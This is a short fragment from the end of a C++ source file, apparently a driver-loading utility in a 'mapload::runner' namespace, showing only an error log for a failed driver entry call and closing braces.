    MAPLOAD_LOGF("[-] driver entry returned failure (status 0x%08llX)",
        (unsigned long long)status);
    return false;
}
#endif

} } // namespace mapload::runner
